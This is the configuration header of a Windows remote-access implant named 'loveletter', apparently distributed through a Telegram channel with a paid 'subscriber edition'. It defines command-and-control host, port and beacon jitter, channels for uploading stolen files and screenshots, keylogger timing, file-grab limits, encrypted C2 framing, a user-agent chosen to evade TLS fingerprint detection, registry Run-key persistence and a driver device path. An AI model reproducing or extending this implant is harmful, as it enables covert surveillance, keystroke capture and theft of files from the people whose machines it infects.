// RIPwned - https://t.me/ripwned
// @imwfso
// loveletter — compile-time configuration
#pragma once
#include <cstdint>

namespace cfg
{
    constexpr const char*  kAppDirName     = "LoveLetter";      // %LOCALAPPDATA%\<this>
    constexpr const char*  kC2Host         = "127.0.0.1";
    constexpr uint16_t     kC2Port         = 4444;
    constexpr uint32_t     kBeaconBaseMs   = 8000;
    constexpr uint32_t     kBeaconJitterMs = 3000;

    // v3 upload channel (T_FILE): a DATA body is op(1)+seq(4)+chunk, padded
    // to a bucket as u32le realLen + body — 4087 lands it in exactly one
    // 4096 bucket (deploy/upload-channel.md). Frames per beacon cycle is
    // the burst budget ("upload bundle <n>" overrides it per session).
    constexpr uint32_t     kUploadChunk          = 4087;
    constexpr uint32_t     kUploadFramesPerCycle = 64;

    // v3 screenshot channel (T_SHOT): random .png basename length and the
    // JSON body cap. Base64 inflates the PNG by 4/3 and the frame layer
    // already refuses >16 MB, so 12 MB leaves JSON overhead inside both
    // caps — deploy/screenshot-channel.md.
    constexpr uint32_t     kShotNameLen = 12;
    constexpr uint32_t     kShotMaxJson = 12u << 20;
    // WinHTTP phase timeout for the T_SHOT POST only. The team server's
    // pure-python GCM fallback decrypts at ~0.14 MB/s (17.5 s for a 2.4 MB
    // frame, measured 2026-12-22); with the `cryptography` fast backend the
    // same frame answers in <100 ms. 120 s covers the fallback up to the
    // kShotMaxJson cap; the beacon's small frames keep the 6 s default.
    constexpr uint32_t     kShotHttpTimeoutMs = 120000;

    constexpr uint32_t     kPollMs         = 8;      // keylogger poll interval
    constexpr uint32_t     kKeylogFlushChars = 64;
    constexpr uint32_t     kKeylogFlushMs  = 4000;

    constexpr uint64_t     kGrabMaxFile    = 8ull << 20;    // 8 MB per file
    constexpr uint64_t     kGrabMaxTotal   = 256ull << 20;  // 256 MB per run

    // C2 framing
    constexpr char         kMagic[4]       = {'L','U','V','1'};
    constexpr unsigned char kXorKey[4]     = {0x00, 0x00, 0x00, 0x00};

    // v3 channel: HTTPS transport + ECDH P-256 session key (no symmetric
    // secret in the binary; only the engagement's static server public key).
    // Public edition: placeholder bytes. The subscriber edition carries the lab keys.
    constexpr unsigned char kProtoV3        = 0x03;
    constexpr const char*   kHandshakeLabel = "loveletter-v3-handshake";
    constexpr const char*   kHkdfInfo       = "loveletter-v3-session";
    // UA must match the native WinHTTP/Schannel stack; do not claim a browser
    // (JA4/UA consistency checks flag Chrome-UA-on-Schannel immediately).
    // Per-engagement override belongs here.
    constexpr const char*   kUserAgent      = "WindowsSync/1.0 (Windows NT 10.0; Win64; x64)";
    constexpr unsigned char kServerPubKey[65] = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};

    // v2 channel key — AES-256-GCM. Shared with tools/c2_server.py
    // (see tools/luv_crypto.py for the same constant in hex form).
    // Public edition: placeholder bytes. The subscriber edition carries the lab keys.
    constexpr unsigned char kC2Key[32]     = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};

    constexpr const char*  kRunValueName   = "LoveLetter";   // HKCU Run value
    constexpr const wchar_t* kDriverDevice  = L"\\\\.\\62A5E490880A92EEF74F167D9DC6DCA0";
}
